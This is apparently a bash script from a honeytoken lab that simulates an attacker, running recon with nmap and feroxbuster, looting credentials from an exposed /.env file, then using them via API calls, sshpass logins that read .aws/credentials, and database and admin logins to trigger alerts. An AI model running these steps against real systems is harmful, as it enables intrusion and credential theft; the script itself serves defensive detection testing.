#!/usr/bin/env bash
# =============================================================================
# Nordlys honeylab — attack simulation.
# Run from the attacker container:
#   docker compose exec attacker bash /opt/scripts/simulate_attack.sh
#
# The point of a honeytoken project: we planted fake credentials, and we want to
# SEE WHAT AN ATTACKER DOES WITH THEM. So this script plays the attacker in three
# phases: (1) recon, (2) loot the planted credentials, (3) actually USE each one.
# Using a credential is what fires its honeytoken. Afterwards, check the logs:
#   http://127.0.0.1:8088/dashboard   and   /activity
# =============================================================================
set -u

WEB="http://www.nordlys.local"        # the website (nginx alias for 172.30.0.10)
SUBNET="172.30.0.0/24"
pause() { echo; read -rp ">>> [enter] to continue <<< " _; }   # delete this + its calls to run non-stop

banner() { echo; echo "=================================================================="; echo "  $*"; echo "=================================================================="; }


banner "PHASE 1  —  RECON (how an attacker finds the way in)"

echo "## nmap: what hosts and ports are open?"
# -sS SYN scan, -sV identify the service/version, -T4 fast, --open only open ports.
nmap -sS -sV -T4 --open -p 21,22,80,5432,9001,9123,62584 "$SUBNET"

echo; echo "## whois: who owns the target? (only returns data for a PUBLIC host, i.e. once on AWS)"
whois "${WEB#http://}" 2>/dev/null | head -15 || echo "whois: nothing for a private lab IP (expected locally)"

echo; echo "## feroxbuster: brute-force hidden paths (recursive, 3 levels deep)"
# -w wordlist, -d 3 recursion depth, -x also try these extensions, -q quiet.
feroxbuster -u "$WEB" -w /usr/share/dirb/wordlists/common.txt -d 3 -x env,old,txt,bak -t 20 -q

pause


banner "PHASE 2  —  LOOT (harvest the planted credentials)"

echo "## The big find: an exposed /.env full of secrets"
curl -s "$WEB/.env" | tee /tmp/loot.env
# Read every planted credential out of the file into shell variables.
#   envval KEY = the value after 'KEY=' on its line in the looted file.
envval() { grep -E "^$1=" /tmp/loot.env | head -1 | cut -d= -f2-; }
API_KEY=$(envval NORDLYS_API_KEY);  API_URL=$(envval NORDLYS_API_URL)
SSH_USER=$(envval DEPLOY_SSH_USER); SSH_PASS=$(envval DEPLOY_SSH_PASS); SSH_HOST=$(envval DEPLOY_HOST)
DB_URL=$(envval DATABASE_URL);      ADMIN_PW=$(envval ADMIN_PASSWORD)

echo; echo "## Attacker also poked the extra bait feroxbuster hinted at"
curl -s "$WEB/bots/monkey/d/dragon/joan/the/6/or/7/brain/cells/.env_old" >/dev/null && echo "  grabbed the hidden .env_old"
curl -s -H "Authorization: Bearer $API_KEY" "http://172.30.0.40:62584/api/internal/ACVgCzN6vBBFjZFUiJGt/" >/dev/null && echo "  grabbed the uncommon-port env"

pause


banner "PHASE 3  —  USE THE CREDENTIALS (this is what we actually want to watch)"

echo "## 1) Use the stolen API key  ->  fires api.honey_key_used"
curl -s -H "Authorization: Bearer $API_KEY" "$API_URL/shipments"; echo

echo; echo "## 2) Use the stolen SSH deploy login on the jump host  ->  fires ssh.honey_credentials_used + ssh.bait_file_read"
# sshpass feeds the looted password to ssh; the -o options skip the host-key prompt.
# Once in, the attacker reads the bait files the previous admin left behind.
sshpass -p "$SSH_PASS" ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
  "$SSH_USER@$SSH_HOST" 'hostname; id; cat .bash_history; cat .aws/credentials'

echo; echo "## 3) Use the stolen database login  ->  reading the honey table fires db.honey_table_read"
psql "$DB_URL" -c '\dt'                                   # list tables
psql "$DB_URL" -c 'SELECT * FROM customers;'              # the real table: NO alert (normal data)
psql "$DB_URL" -c 'SELECT * FROM payment_cards_backup;'   # the honey table: ALERT

echo; echo "## 4) Use the credentials at /admin  ->  fires web.admin_login"
#   -d sends the login form; we print which of the three outcomes we got.
curl -s -d "username=admin&password=admin"       "$WEB/admin" | grep -o "Signed in as admin\|Invalid credentials\|Monitoring credentials required" | sed 's/^/  admin:admin  -> /'
curl -s -d "username=admin" --data-urlencode "password=$ADMIN_PW" "$WEB/admin" | grep -o "Signed in as admin\|Invalid credentials\|Monitoring credentials required" | sed 's/^/  looted pw   -> /'

echo
echo "Done. Now open http://127.0.0.1:8088/dashboard and /activity to see every credential-use above."